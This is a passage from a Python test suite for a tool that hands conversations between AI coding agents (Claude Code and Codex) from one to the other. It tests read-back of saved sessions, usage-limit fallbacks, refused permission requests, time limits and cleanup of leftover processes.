        self.assertEqual(len(asked), 1)
        self.names_the_shipped_file(asked[0], home)
        self.assertEqual(self.doc_of(handoffs, lane, self.OLD_NAMES[old]).read_text(), DOC)

    def test_a_switch_turn_names_the_shipped_file_for_claude_code(self):
        self.shipped_switch("claude")

    def test_a_switch_turn_names_the_shipped_file_for_codex_too(self):
        self.shipped_switch("codex")

    def test_a_handoff_that_cannot_start_ends_the_projects_next_reply_with_one_plain_line_once(self):
        mine, lane, folder, handoffs = self.writes("silent-never")
        mine.handoff_instructions = str(self.root / "no-such-file" / "handoff-instructions.md")
        self.due_now(lane)
        self.assertTrue(until(lambda: self.said(mine, "did not start: Facilitator's handoff instructions are missing"), 15))
        # still due: nothing was written, and the conversation goes on as it was
        self.assertEqual((self.stage(lane), self.tries(lane), self.handoff_prompts()), ("due", 0, []))
        line = lanes.cards.no_handoff_line("Facilitator's handoff instructions are missing")
        self.assertEqual(line, "Facilitator could not hand this conversation off to a new one (Facilitator's handoff "
                               "instructions are missing), so it goes on as it is.")
        card = self.say(lane, "Next", "words after the skipped handoff")
        self.assertEqual(self.reply_of(card), "ECHO: words after the skipped handoff\n\n" + line)
        # told once, not on every reply
        again = self.say(lane, "After", "words after the line")
        self.assertEqual(self.reply_of(again), "ECHO: words after the line")
        self.assertEqual(self.said(mine, "did not start"), 1)

    def test_a_conversation_that_skipped_its_handoff_for_want_of_the_file_hands_off_at_its_next_quiet_moment_once_it_is_there(self):
        mine, lane, folder, handoffs = self.writes("skipped-then-there")
        mine.handoff_instructions = str(self.root / "no-such-file" / "handoff-instructions.md")
        self.due_now(lane)
        self.assertTrue(until(lambda: self.said(mine, "did not start: Facilitator's handoff instructions are missing"), 15))
        self.assertEqual(self.stage(lane), "due")
        # an update brought the file: the conversation is still due and its handoff goes ahead when it is next quiet
        mine.handoff_instructions = str(self.skill)
        with mock.patch.object(lanes, "now", lambda: LATER):
            card = self.say(lane, "Next", "words after the file came")
            self.assertTrue(until(lambda: self.stage(lane) == "fresh due", 30), (self.entry(lane), mine.notes))
        self.assertEqual(self.board.card(card).get("reply"), "ECHO: words after the file came\n\n"
                         + lanes.cards.no_handoff_line("Facilitator's handoff instructions are missing"))
        self.assertEqual(self.doc_of(handoffs, lane).read_text(), DOC)
        self.assertEqual(len(self.handoff_prompts()), 1)

    def test_the_wait_while_the_plans_usage_is_at_the_mark_stays_silent_on_every_reply(self):
        limits = self.root / "silent-limits.json"
        limits.write_text(json.dumps({"seven_day": {"used_percentage": 98, "resets_at": time.time() + 3600}}))
        mine, lane, folder, handoffs = self.duo("silent-limit", limits=limits)
        self.due_now(lane)
        self.assertTrue(until(lambda: self.said(mine, "did not start: the Claude plan's weekly limit is at 98%"), 15),
                        mine.notes)
        for words in ("words while it waits", "more words while it waits"):
            card = self.say(lane, "Waiting", words)
            self.assertEqual(self.reply_of(card), "ECHO: " + words)       # no line: the log alone says it
        self.assertEqual((self.stage(lane), self.handoff_prompts()), ("due", []))
        self.assertEqual(mine._running[lane].notice.line(), "")

    def test_an_old_agent_that_only_met_a_rate_limit_is_switched_with_no_doc_as_any_failure_is(self):
        # no false firing: a passing rate limit is no sign that the plan has run out, so no separate agent starts
        # (failed_switch: the other agent's first conversation has the first id, and no program loaded the old one)
        mine, lane = self.failed_switch("switch-rate", "codex", codex={"FAKE_CODEX_HANDOFF": "ratelimit"})
        self.assertFalse(self.said(mine, "usage limit is reached"), mine.notes)
        self.assertTrue(self.said(mine, "its agent refused the turn"), mine.notes)
        self.assertEqual(list(self.handoffs_of(lane).glob("conversation-*")), [])

    def test_an_old_agent_that_met_words_near_the_usage_limit_phrases_is_switched_with_no_doc(self):
        # no false firing: the near miss ("the plan's usage limit was reached") starts no separate agent, with
        # the five-hour window of the plan shown used up as well
        limits = self.root / "near-limits.json"
        mine, lane = self.failed_switch("switch-near", claude={"FAKE_ACP_HANDOFF": "limit"}, limits=limits)
        self.assertEqual(json.loads(limits.read_text())["five_hour"]["used_percentage"], 100)
        self.assertTrue(self.said(mine, "its agent refused the turn"), mine.notes)
        self.assertEqual(list(self.handoffs_of(lane).glob("conversation-*")), [])
        self.assertFalse(self.codex_sessions.exists() and "fake-codex-2" in self.codex_sessions.read_text())

    # -- reading a conversation back, through the agent's own program
    def off_with_two_cards(self, name, old, **more):
        """A conversation of the stand-in old that answered two cards and went off, its program ended: (the
        Lanes, the lane, the folder, its record entry, the lane's handoffs folder, a path for the file)."""
        mine, lane, folder, handoffs = self.duo(name, old, **more)
        second = self.say(lane, "Second", "more words for the record")
        self.assertEqual(self.reply_of(second), "ECHO: more words for the record")
        self.assertTrue(until(lambda: self.entry(lane)["working"] == [], 10))
        self.assertTrue(until(lambda: not self.board.holds_claim(lane), 10))
        self.move(34)
        self.assertTrue(until(lambda: mine.running() == [], 15), mine.notes)
        self.assertEqual(self.entry(lane)["state"], "off")
        entry = self.entry(lane)
        path = lanes._read_back_path(handoffs, entry["name"], LATER)
        return mine, lane, folder, entry, handoffs, path

    def helper_of(self, mine, lane, folder, entry, agent=None):
        return lanes._Helper(mine, lane, agent or entry["agent"], None, "", entry["folder"], folder.name)

    def read_back_runs(self, old):
        mine, lane, folder, entry, handoffs, path = self.off_with_two_cards("readback-" + old, old)
        stale = handoffs / "conversation-opus-irm-01-1-20261101-010101.txt"
        stale.write_text("left by a run that was cut off")
        kept = handoffs / "conversation-notes.md"
        kept.write_text("not a read-back file")
        helper = self.helper_of(mine, lane, folder, entry)
        runs, closed = [], self.logged("closed")
        real = helper._record_program

        def recorded():
            real()
            runs.append(self.entry(lane))
        helper._record_program = recorded
        prompts, posts = self.prompts_sent(), self.posts()
        with mock.patch.object(lanes, "now", lambda: LATER):
            size, count, why = helper.read_back(entry, path)
        self.assertIsNone(why)
        text = Path(path).read_text()
        self.assertEqual((size, count), (len(text.encode()), text.count("\n")))
        self.assertEqual(stat.S_IMODE(os.stat(path).st_mode), 0o600)
        stamp = time.localtime(LATER)
        label = mine.table[old]["label"]
        self.assertEqual(text.split("\n")[0], "The conversation %s (%s, session %s) on the project %s, as %s read it "
                         "back from its saved file on %s at %s. Oldest first; the newest part is at the end."
                         % (entry["name"], label, self.SESSIONS[old], folder.name, label,
                            time.strftime("%Y-%m-%d", stamp), time.strftime("%H:%M", stamp)))
        self.assertIn("=== Message to the agent ===\nHISTORY user words", text)
        self.assertIn("=== The agent ===\nHISTORY agent words", text)
        for prompt in prompts:
            self.assertIn(prompt, text)
        self.assertIn("ECHO: words of the first card", text)
        self.assertIn("ECHO: more words for the record", text)
        self.assertIn("=== Tool call: Read a file (read, completed) ===\nInput: {\"path\":\"x\"}", text)
        self.assertIn("FILE TEXT", text)
        self.assertNotIn("99999", text)
        self.assertNotIn("usage", text)
        # the program was started again and loaded the conversation, then its session was closed and it ended
        self.assertEqual(self.picked_up(), [("load", self.SESSIONS[old])])
        self.assertEqual(self.logged("closed"), closed + [self.SESSIONS[old]])
        with self.assertRaises(ProcessLookupError):
            os.killpg(helper.client.pgid, 0)
        # its pid fields were in the record while it ran (so a dead operator's leftover is ended), and are cleared
        self.assertEqual([one["pid"] for one in runs], [helper.client.pgid])
        self.assertTrue(all(isinstance(one["pid_start"], int) for one in runs), runs)
        after = self.entry(lane)
        self.assertEqual((after.get("pid"), after.get("pid_start")), (None, None))
        self.assertEqual({k: v for k, v in after.items() if k not in ("pid", "pid_start")},
                         {k: v for k, v in entry.items() if k not in ("pid", "pid_start")})
        # nothing was asked of the agent or posted, and the earlier file is gone
        self.assertEqual((self.prompts_sent(), self.posts()), (prompts, posts))
        self.assertEqual(sorted(p.name for p in handoffs.glob("conversation-*")),
                         sorted(["conversation-notes.md", Path(path).name]))
        self.assertFalse(stale.exists())
        self.assertTrue(kept.exists())

    def test_a_claude_code_conversation_is_read_back_into_a_private_text_file_through_session_load(self):
        self.read_back_runs("claude")

    def test_a_codex_conversation_is_read_back_into_a_private_text_file_through_session_load(self):
        self.read_back_runs("codex")

    def test_an_agent_that_offers_no_session_load_fails_the_read_back_with_that_why(self):
        mine, lane, folder, entry, handoffs, path = self.off_with_two_cards(
            "readback-no-load", "claude", claude={"FAKE_ACP_WAY": "resume-only"})
        helper = self.helper_of(mine, lane, folder, entry)
        self.assertEqual(helper.read_back(entry, path), (None, None, "its agent offers no session/load"))
        self.assertFalse(os.path.lexists(path))
        self.assertEqual(self.picked_up(), [])
        with self.assertRaises(ProcessLookupError):
            os.killpg(helper.client.pgid, 0)
        self.assertEqual((self.entry(lane).get("pid"), self.entry(lane).get("pid_start")), (None, None))

    def test_a_conversation_the_agent_no_longer_knows_fails_the_read_back_and_leaves_no_file(self):
        mine, lane, folder, entry, handoffs, path = self.off_with_two_cards("readback-gone", "codex")
        helper = self.helper_of(mine, lane, folder, entry)
        size, count, why = helper.read_back({**entry, "session": "fake-codex-9"}, path)
        self.assertEqual((size, count), (None, None))
        self.assertIn("Session not found", why)
        self.assertFalse(os.path.lexists(path))
        with self.assertRaises(ProcessLookupError):
            os.killpg(helper.client.pgid, 0)
        self.assertEqual((self.entry(lane).get("pid"), self.entry(lane).get("pid_start")), (None, None))

    def test_a_load_that_never_answers_fails_the_read_back_within_its_time_limit_and_ends_the_program(self):
        trouble = self.root / "trouble.json"
        trouble.write_text(json.dumps({"left": 1, "how": "stall"}))
        mine, lane, folder, entry, handoffs, path = self.off_with_two_cards(
            "readback-stall", "claude", claude={"FAKE_ACP_RESUME_TROUBLE": str(trouble)})
        helper = self.helper_of(mine, lane, folder, entry)
        with mock.patch.object(acp, "PICK_UP_SECONDS", 2):
            size, count, why = helper.read_back(entry, path)
        self.assertEqual((size, count), (None, None))
        self.assertTrue(why, why)
        self.assertFalse(os.path.lexists(path))
        with self.assertRaises(ProcessLookupError):
            os.killpg(helper.client.pgid, 0)

    def test_an_agent_the_table_does_not_know_and_a_file_that_cannot_be_written_each_fail_with_their_words(self):
        mine, lane, folder, entry, handoffs, path = self.off_with_two_cards("readback-words", "claude")
        helper = self.helper_of(mine, lane, folder, entry, agent="nope")
        size, count, why = helper.read_back(entry, path)
        self.assertEqual((size, count), (None, None))
        self.assertIn("does not know an agent called 'nope'", why)
        self.assertIsNone(helper.client)
        helper = self.helper_of(mine, lane, folder, entry)
        size, count, why = helper.read_back(entry, str(handoffs / "no-such-folder" / "conversation-x.txt"))
        self.assertEqual((size, count), (None, None))
        self.assertIn("could not be written", why)
        with self.assertRaises(ProcessLookupError):
            os.killpg(helper.client.pgid, 0)
        self.assertEqual((self.entry(lane).get("pid"), self.entry(lane).get("pid_start")), (None, None))
        self.assertEqual(self.picked_up(), [])

    # -- the separate agent: the old agent's plan has run out, and a one-off agent on the other agent writes the doc
    OUT_WORDS = {"claude": "You've hit your limit · resets 3pm", "codex": "You've hit your usage limit."}
    OLD_LABELS = {"claude": "Claude Code", "codex": "Codex"}
    PLANS = {"claude": "Claude", "codex": "ChatGPT"}
    ONE_OFF = {"claude": "fake-codex-1", "codex": "fake-session-1"}        # the separate agent's own conversation
    NEW_SESSIONS = {"claude": "fake-codex-2", "codex": "fake-session-2"}    # the new conversation, after it
    # how the stand-in of the other agent (the one-off's) is told to answer, by the old agent's kind
    HOLD = {"claude": {"FAKE_CODEX_HANDOFF_SECONDS": "4"}, "codex": {"FAKE_ACP_HANDOFF_SECONDS": "4"}}
    STALL = {"claude": {"FAKE_CODEX_HANDOFF": "stall"}, "codex": {"FAKE_ACP_HANDOFF": "stall"}}
    NONE = {"claude": {"FAKE_CODEX_HANDOFF": "none"}, "codex": {"FAKE_ACP_HANDOFF": "none"}}
    OUT = {"claude": {"FAKE_CODEX_HANDOFF": "out"}, "codex": {"FAKE_ACP_HANDOFF": "out"}}
    ASK = {"claude": {"FAKE_CODEX_HANDOFF": "ask"}, "codex": {"FAKE_ACP_HANDOFF": "ask"}}
    REJECTED = {"claude": {"outcome": "selected", "optionId": "cancel"},      # the option that rejects, by agent
                "codex": {"outcome": "selected", "optionId": "reject"}}

    def plans_out(self, old, one_off=None, old_extra=None):
        """The keywords of duo for a lane whose old agent (claude or codex) answers its switch doc turn with its
        plan's usage-limit error, and whose other agent, the one-off, answers as one_off says."""
        mine = {"claude": {"FAKE_ACP_HANDOFF": "out"}, "codex": {"FAKE_CODEX_HANDOFF": "out"}}[old]
        other = {"claude": "codex", "codex": "claude"}[old]
        return {old: {**mine, **(old_extra or {})}, other: dict(one_off or {})}

    def conversations(self, handoffs):
        return sorted(handoffs.glob("conversation-*"))

    def elsewhere_runs(self, old):
        new = {"claude": "codex", "codex": "claude"}[old]
        mine, lane, folder, handoffs = self.duo("elsewhere-" + old, old, **self.plans_out(old, self.HOLD[old]))
        name, before = self.OLD_NAMES[old], self.posts()
        with mock.patch.object(lanes, "now", lambda: LATER):
            mine.follow(self.ASKS[old])
            # the old agent's own turn ends in its plan's usage-limit error, and a separate agent on the other agent
            # is asked in its place, holding its turn a moment
            self.assertTrue(until(lambda: len(self.handoff_prompts()) == 2, 40), (self.entry(lane), mine.notes))
            transcript = lanes._read_back_path(handoffs, name, LATER)
            self.assertTrue(until(lambda: os.path.exists(transcript), 10), mine.notes)
            # meanwhile: the old agent is gone, its conversation is read back into one private file, and the lane is
            # held: nothing of it is quiet, and no card starts it
            self.assertEqual(stat.S_IMODE(os.stat(transcript).st_mode), 0o600)
            text = Path(transcript).read_text()
            self.assertIn("HISTORY user words", text)
            self.assertIn("ECHO: words of the first card", text)
            self.assertFalse(mine.nothing_running())
            self.assertEqual(mine.running(), [])
            held = self.entry(lane)
            self.assertEqual((held["state"], held["session"]), ("off", self.SESSIONS[old]))
            self.assertEqual((held["handoff"]["stage"], held["handoff"]["by"], held["handoff"]["read_back"]),
                             ("writing", new, transcript))
            self.assertEqual(self.conversations(handoffs), [Path(transcript)])
            self.assertTrue(until(lambda: self.stage(lane) == "fresh due", 40), (self.entry(lane), mine.notes))
        self.assertTrue(until(lambda: mine.nothing_running(), 15), mine.notes)
        # the doc is the separate agent's: kept, private, listed, the conversation file gone, and the one-off's
        # conversation counted as a past one at once
        doc = self.doc_of(handoffs, lane, name)
        kept = self.entry(lane)
        self.assertEqual(kept["handoff"], {"stage": "fresh due", "since": LATER, "doc": str(doc), "tries": 1})
        self.assertEqual(doc.read_text(), DOC)
        self.assertEqual(stat.S_IMODE(doc.stat().st_mode), 0o600)
        self.assertEqual(self.moc(lane), ["- [[%s]]" % doc.stem])
        self.assertEqual(self.conversations(handoffs), [])
        self.assertEqual((kept["state"], kept["session"], kept["past_sessions"]), ("off", self.SESSIONS[old],
                                                                                 [self.ONE_OFF[old]]))
        self.assertEqual((kept.get("pid"), kept.get("pid_start")), (None, None))      # its program ended
        # the old program ended, a second one loaded its conversation and ended, and the one-off opened a session of
        # its own in the project's folder, given the handoffs folder, and closed it
        self.assertEqual(self.picked_up(), [("load", self.SESSIONS[old])])
        self.assertEqual(self.logged("closed"), [self.SESSIONS[old], self.SESSIONS[old], self.ONE_OFF[old]])
        self.assertEqual([json.loads(line)["cwd"] for line in self.cwds.read_text().splitlines()],
                         [str(folder), str(folder)])
        self.assertEqual([d for d in self.logged("directories") if d["how"] == "new"],
                         [{"how": "new", "folders": [str(handoffs), str(self.attachments_of(lane))]}] * 2)
        # its message names the conversation file as it was while it ran, its size, the old conversation and
        # what the old agent said
        seen = self.logged("transcript")
        self.assertEqual([one["path"] for one in seen], [transcript])
        day = time.strftime("%Y%m%d", time.localtime(LATER))
        asked = self.handoff_prompts()
        self.assertEqual(asked[1], lanes.cards.separate_text(
            self.OLD_LABELS[old], self.LABELS[old], self.PLANS[old], self.OUT_WORDS[old], name, transcript,
            seen[0]["bytes"], seen[0]["lines"], None, str(self.skill), str(doc), day,
            lessons=(str(handoffs / lanes.LESSONS), None, 0)))       # no lessons file yet: the request says so
        self.assertIn("The person switched this project's agent from %s to %s" % (self.OLD_LABELS[old],
                                                                                  self.LABELS[old]), asked[1])
        self.assertIn(self.OUT_WORDS[old], asked[1])
        self.assertEqual(self.posts(), before)          # nothing was posted on any card
        # the lane's next card starts the other agent from the doc, and the old conversation is a past one
        self.use(20000)
        card = self.next_card(mine, lane, folder, "words for the other agent")
        self.assertEqual(self.reply_of(card), "ECHO: words for the other agent")
        first = self.prompts_seen()[-1]
        self.assertTrue(first.startswith(self.first_prompt(lane, folder, card, text=DOC, previous=name)), first)
        self.assertTrue(until(lambda: self.entry(lane)["session"] == self.NEW_SESSIONS[old], 10), self.entry(lane))
        done = self.entry(lane)
        self.assertEqual((done["agent"], done["past_sessions"], done["handoff"], done["fresh"]),
                         (new, [self.ONE_OFF[old], self.SESSIONS[old]], None, None))
        self.assertEqual(self.posts(), {**before, card: 1})

    def test_when_claude_codes_plan_ran_out_a_separate_codex_writes_the_doc_from_the_read_back_conversation(self):
        self.elsewhere_runs("claude")

    def test_when_codexs_plan_ran_out_a_separate_claude_code_writes_the_doc_from_the_read_back_conversation(self):
        self.elsewhere_runs("codex")

    def test_a_full_limits_file_alone_does_not_start_a_separate_agent_while_the_old_agent_can_write_its_doc(self):
        limits = self.root / "full-limits.json"
        soon = time.time() + 3600
        limits.write_text(json.dumps({name: {"used_percentage": 100, "resets_at": soon}
                                      for name in ("five_hour", "seven_day", acp.FABLE_WINDOW)}))
        mine, lane, folder, handoffs = self.duo("elsewhere-full", limits=limits)
        with mock.patch.object(lanes, "now", lambda: LATER):
            mine.follow(self.ASKS["claude"])
            self.assertTrue(until(lambda: self.stage(lane) == "fresh due", 40), (self.entry(lane), mine.notes))
        self.assertTrue(until(lambda: mine.running() == [], 15), mine.notes)
        # the old agent wrote its own doc, in the one turn that was asked
        asked = self.handoff_prompts()
        self.assertEqual(len(asked), 1)
        self.assertIn("The person switched this project's agent to Codex", asked[0])
        self.assertEqual(self.doc_of(handoffs, lane).read_text(), DOC)
        self.assertEqual(self.conversations(handoffs), [])
        self.assertEqual((self.picked_up(), self.logged("closed")), ([], [self.SESSIONS["claude"]]))
        self.assertFalse(self.codex_sessions.exists())
        self.assertEqual(self.entry(lane).get("past_sessions") or [], [])

    # -- both plans out
    def both_out(self, name, reset):
        """Both plans have run out: the one waiting card gets the one reply, the old conversation is kept and
        no other agent starts; the same card is not tried again, and a newer message redoes the switch from the
        start once reset ("old": Claude Code's plan, which writes its own doc; "other": Codex's, whose separate
        agent writes it) has come."""
        mine, lane, folder, handoffs = self.duo(name, **self.plans_out("claude", self.OUT["claude"],
                                                                       {"FAKE_ACP_HANDOFF_SECONDS": "3"}))
        before = self.posts()
        mine.follow(self.ASKS["claude"])
        self.assertTrue(until(lambda: len(self.handoff_prompts()) == 1, 20), mine.notes)
        waiting = self.say(lane, "Waiting", "words that wait during the switch")      # no listen call is open now
        since = time.time()
        words = lanes.cards.both_plans_out("Claude", "ChatGPT", "Codex")
        self.assertEqual(words, "Your Claude and ChatGPT plans have both reached their usage limits, so this project "
                                "can't switch to Codex yet. Send a new message on the card once either limit resets, "
                                "and Facilitator will try again.")
        reply = self.reply_of(waiting, 60)
        self.assertTrue(reply.startswith(words), reply)
        time.sleep(1.5)
        self.assertEqual(self.posts(), {**before, waiting: 1})         # exactly one reply, and nothing else posted
        kept = self.entry(lane)
        self.assertEqual((kept["state"], kept["agent"], kept["session"], kept.get("handoff"), kept.get("fresh"),
                          kept.get("no_doc_for")), ("off", "claude", self.SESSIONS["claude"], None, None, None))
        self.assertEqual(kept["past_sessions"], ["fake-codex-1"])      # the separate agent's conversation
        self.assertEqual((mine.running(), self.conversations(handoffs), list(handoffs.glob("handoff-*"))), ([], [], []))
        self.assertEqual(self.said(mine, "answered a card with why the agent did not start (lane %s)" % lane), 1)
        # the same card is not tried again: nothing starts for a message no newer than the reply
        self.assertEqual(mine.want([{"lane": lane, "folder": str(folder), "project": folder.name, "since": since - 60,
                                     "trusted": True}]), [])
        self.assertEqual(mine.running(), [])
        # a newer message tries the whole switch again, from the start
        mine.table["claude"]["env"].pop("FAKE_ACP_HANDOFF_SECONDS")
        if reset == "old":
            mine.table["claude"]["env"]["FAKE_ACP_HANDOFF"] = "write"
        else:
            mine.table["codex"]["env"]["FAKE_CODEX_HANDOFF"] = "write"
        self.use(20000)
        newer = self.say(lane, "Newer", "words after the plan reset")
        self.wants(mine, lane, folder)              # picks the old conversation up, which switches again
        self.assertTrue(until(lambda: self.stage(lane) == "fresh due", 60), (self.entry(lane), mine.notes))
        self.assertTrue(until(lambda: mine.running() == [], 15), mine.notes)
        self.assertFalse(self.board.card(newer).get("reply"))
        self.wants(mine, lane, folder)              # the other agent starts from the doc and answers it
        self.assertEqual(self.reply_of(newer), "ECHO: words after the plan reset", (self.entry(lane), mine.notes))
        first = self.prompts_seen()[-1]
        self.assertTrue(first.startswith(self.first_prompt(lane, folder, newer, "Newer", DOC)), first)
        self.assertEqual(self.entry(lane)["agent"], "codex")
        self.assertEqual(self.posts()[waiting], 1)
        return mine, lane

    def test_with_both_plans_out_the_waiting_card_gets_one_reply_and_a_newer_message_tries_again_once_claude_resets(self):
        mine, lane = self.both_out("both-out-old", "old")
        self.assertEqual(len(self.handoff_prompts()), 3)        # the first try's two, then the old agent's own doc

    def test_with_both_plans_out_a_newer_message_tries_again_and_a_separate_agent_writes_once_only_codex_resets(self):
        mine, lane = self.both_out("both-out-other", "other")
        self.assertEqual(len(self.handoff_prompts()), 4)        # the first try's two, then both again

    # -- the one-off cannot write it, for a reason other than its plan
    def one_off_fails(self, name, old, one_off, why):
        """The one-off ends with no doc: the handoff is as it was, the record names the setting, the file is
        gone, and the other agent starts with no doc at the next card. The Lanes, the lane and its folder."""
        mine, lane, folder, handoffs = self.duo(name, old, **self.plans_out(old, one_off))
        new = {"claude": "codex", "codex": "claude"}[old]
        before = self.posts()
        mine.follow(self.ASKS[old])
        self.assertTrue(until(lambda: self.entry(lane).get("no_doc_for") == self.ASKS[old], 60),
                        (self.entry(lane), mine.notes))
        self.assertTrue(until(lambda: mine.nothing_running(), 15), mine.notes)
        kept = self.entry(lane)
        self.assertEqual((kept["state"], kept["handoff"], kept.get("fresh")), ("off", None, None))
        self.assertEqual(self.conversations(handoffs), [])
        self.assertEqual(list(handoffs.glob("handoff-*")), [])
        self.assertTrue(self.said(mine, why), mine.notes)
        self.assertTrue(self.said(mine, "the other agent starts with no doc"), mine.notes)
        self.assertEqual(self.posts(), before)
        self.use(20000)
        self.assertTrue(kept["no_doc_why"])
        card = self.next_card(mine, lane, folder, "words for the other agent")
        self.assertEqual(self.reply_of(card),
                         "ECHO: words for the other agent\n\n" + lanes.cards.no_doc_line(kept["no_doc_why"]))
        first = self.prompts_seen()[-1]
        self.assertNotIn(PREVIOUS_WORDS, first)
        told = self.told_of(lane)
        self.assertTrue(first.startswith(fake_intro(folder.name, lane, told)), first)
        self.assertTrue(until(lambda: self.entry(lane)["agent"] == new and self.entry(lane).get("handoff") is None,
                              10), self.entry(lane))
        self.assertEqual(self.posts(), {**before, card: 1})
        return mine, lane

    def test_a_separate_agent_that_writes_no_file_has_the_other_agent_start_with_no_doc(self):
        mine, lane = self.one_off_fails("elsewhere-none", "claude", self.NONE["claude"],
                                        "no file was written at the path its turn named")
        done = self.entry(lane)
        self.assertEqual((done["session"], done["past_sessions"], done.get("no_doc_for")),
                         ("fake-codex-2", ["fake-codex-1", "fake-session-1"], None))

    def test_a_separate_claude_code_that_writes_no_file_has_codex_start_with_no_doc(self):
        self.one_off_fails("elsewhere-none-codex", "codex", self.NONE["codex"],
                           "no file was written at the path its turn named")

    def test_a_conversation_that_cannot_be_read_back_has_the_other_agent_start_with_no_doc_and_no_separate_agent(self):
        mine, lane, folder, handoffs = self.duo(
            "elsewhere-no-load", **self.plans_out("claude", old_extra={"FAKE_ACP_WAY": "resume-only"}))
        mine.follow(self.ASKS["claude"])
        self.assertTrue(until(lambda: self.entry(lane).get("no_doc_for") == self.ASKS["claude"], 40),
                        (self.entry(lane), mine.notes))
        self.assertTrue(self.said(mine, "its agent offers no session/load"), mine.notes)
        self.assertTrue(self.said(mine, "the other agent starts with no doc"), mine.notes)
        self.assertEqual((self.entry(lane)["handoff"], self.conversations(handoffs), self.picked_up()), (None, [], []))
        self.assertFalse(self.codex_sessions.exists())          # no separate agent was started
        why = self.entry(lane)["no_doc_why"]
        self.assertIn("its agent offers no session/load", why)
        card = self.next_card(mine, lane, folder, "words for the other agent")
        self.assertEqual(self.reply_of(card), "ECHO: words for the other agent\n\n" + lanes.cards.no_doc_line(why))
        self.assertEqual((self.entry(lane)["agent"], self.entry(lane)["session"]), ("codex", "fake-codex-1"))

    def test_a_request_for_an_ok_in_the_separate_agent_is_refused_at_once_and_posts_nothing(self):
        for old in ("claude", "codex"):
            with self.subTest(old):
                self.setUp()
                mine, lane = self.one_off_fails("elsewhere-ask-" + old, old, self.ASK[old],
                                                "refused a request for an OK from the helper agent of lane")
                self.assertEqual(self.logged("permission"), [self.REJECTED[old]])
                self.assertTrue(self.said(mine, "(Write the handoff doc)"), mine.notes)

    def test_a_separate_agent_that_never_ends_is_stopped_at_the_time_limit_and_the_other_agent_starts_with_no_doc(self):
        with mock.patch.object(lanes, "HANDOFF_TURN_SECONDS", 3), mock.patch.object(lanes, "HANDOFF_STOP_SECONDS", 2):
            mine, lane = self.one_off_fails("elsewhere-stuck", "claude", self.STALL["claude"],
                                            "did not end once it was stopped")

    def test_a_separate_agent_whose_program_ends_in_its_turn_has_the_other_agent_start_with_no_doc(self):
        mine, lane = self.one_off_fails("elsewhere-crash", "codex", {"FAKE_ACP_HANDOFF": "crash"},
                                        "its program ended")
        self.assertTrue(self.said(mine, "the helper agent of lane %s failed" % lane), mine.notes)

    def test_a_partial_doc_the_old_agent_left_is_named_to_the_separate_agent_inside_a_sentence(self):
        mine, lane, folder, handoffs = self.duo("elsewhere-partial", **self.plans_out(
            "claude", old_extra={"FAKE_ACP_HANDOFF": "out-partial"}))
        name = self.OLD_NAMES["claude"]
        with mock.patch.object(lanes, "now", lambda: LATER):
            mine.follow(self.ASKS["claude"])
            self.assertTrue(until(lambda: self.stage(lane) == "fresh due", 60), (self.entry(lane), mine.notes))
        partial, doc = self.doc_of(handoffs, lane, name), self.entry(lane)["handoff"]["doc"]
        self.assertEqual(partial.read_text(), "PARTIAL")
        self.assertEqual(doc, str(partial)[:-3] + "-2.md")          # the next name, the first being taken
        self.assertEqual(Path(doc).read_text(), DOC)
        asked = self.handoff_prompts()[1]
        self.assertIn("It had started writing its doc in %s before its plan ran out; that file may be unfinished, "
                      "and you may use what it holds." % partial, asked)
        self.assertNotIn("\n%s\n" % partial, asked)        # not on a line of its own: only the doc's path is
        self.assertEqual(self.moc(lane), ["- [[%s]]" % Path(doc).stem])

    # -- the operator ends
    def test_an_operator_that_ends_in_the_separate_agents_turn_leaves_the_record_writing_and_the_next_start_redoes_the_switch(self):
        mine, lane, folder, handoffs = self.duo("elsewhere-end", **self.plans_out("claude", self.STALL["claude"]))
        before = self.posts()
        mine.follow(self.ASKS["claude"])
        self.assertTrue(until(lambda: len(self.handoff_prompts()) == 2, 40), (self.entry(lane), mine.notes))
        marks = self.entry(lane)["handoff"]
        self.assertEqual((marks["stage"], marks["by"], marks["switch"]), ("writing", "codex", "codex"))
        # nothing of the lane is quiet, and a card that comes is not started
        self.assertFalse(mine.nothing_running())
        card = self.say(lane, "During", "words that come during the separate agent")
        self.assertEqual(mine.want([{"lane": lane, "folder": str(folder), "project": folder.name,
                                     "since": time.time(), "trusted": True}]), [])
        self.assertEqual(mine.running(), [])
        pid = self.entry(lane)["pid"]
        self.assertTrue(pid)
        mine.close_all()
        # the separate agent's program has ended, and the record keeps the switch doc as written by it, off
        self.assertTrue(until(lambda: self._gone(pid), 10))
        kept = self.entry(lane)
        self.assertEqual((kept["state"], kept["handoff"]["stage"], kept["handoff"]["by"]), ("off", "writing", "codex"))
        self.assertEqual((self.conversations(handoffs), self.posts()), ([], {**before, card: 0}))
        # the next operator picks the old conversation up, puts the handoff back as it was and switches again
        again = self.duo_lanes()
        again.follow(self.ASKS["claude"])
        again.reload()
        self.use(20000)
        self.wants(again, lane, folder)
        self.assertTrue(until(lambda: self.stage(lane) == "fresh due", 60), (self.entry(lane), again.notes))
        self.assertTrue(self.said(again, "the switch doc of lane %s was not written (the operator or the app ended "
                                         "during its turn, which was lost); the handoff is back as it was" % lane),
                        again.notes)
        self.assertTrue(until(lambda: again.running() == [], 15), again.notes)
        self.wants(again, lane, folder)
        self.assertEqual(self.reply_of(card), "ECHO: words that come during the separate agent")
        self.assertEqual(self.entry(lane)["agent"], "codex")
        self.assertEqual(self.posts()[card], 1)

    def test_a_dead_operators_separate_agent_is_ended_by_the_next_operator_from_the_lanes_pid_fields(self):
        mine, lane, folder, handoffs = self.duo("elsewhere-killed", **self.plans_out("claude", self.STALL["claude"]))
        mine.follow(self.ASKS["claude"])
        self.assertTrue(until(lambda: len(self.handoff_prompts()) == 2, 40), (self.entry(lane), mine.notes))
        pid = self.entry(lane)["pid"]
        self.assertTrue(pid and isinstance(self.entry(lane)["pid_start"], int), self.entry(lane))
        mine._closing.set()         # this operator does no more: it is taken for dead
        again = self.duo_lanes()
        self.assertEqual(again.end_leftovers(), 1)
        self.assertTrue(until(lambda: self._gone(pid), 10), "the separate agent's program was left running")
        self.assertTrue(self.said(again, "ended the program of an agent a dead operator left running"), again.notes)
        self.assertEqual((self.entry(lane).get("pid"), self.entry(lane).get("pid_start")), (None, None))

    @staticmethod
    def _gone(pid):
        try:
            os.killpg(pid, 0)
        except ProcessLookupError:
            return True
        return False

    # -- a handoff never stalls: the end waits for the old conversation's next quiet second, a failed doc is tried again by
    # time, and a poll starts any handoff no conversation carries on
    def runs_a_while(self, mine, lane, seconds, words=None):
        """For this test, something of the lane's conversation still runs for seconds after its doc is kept: the look
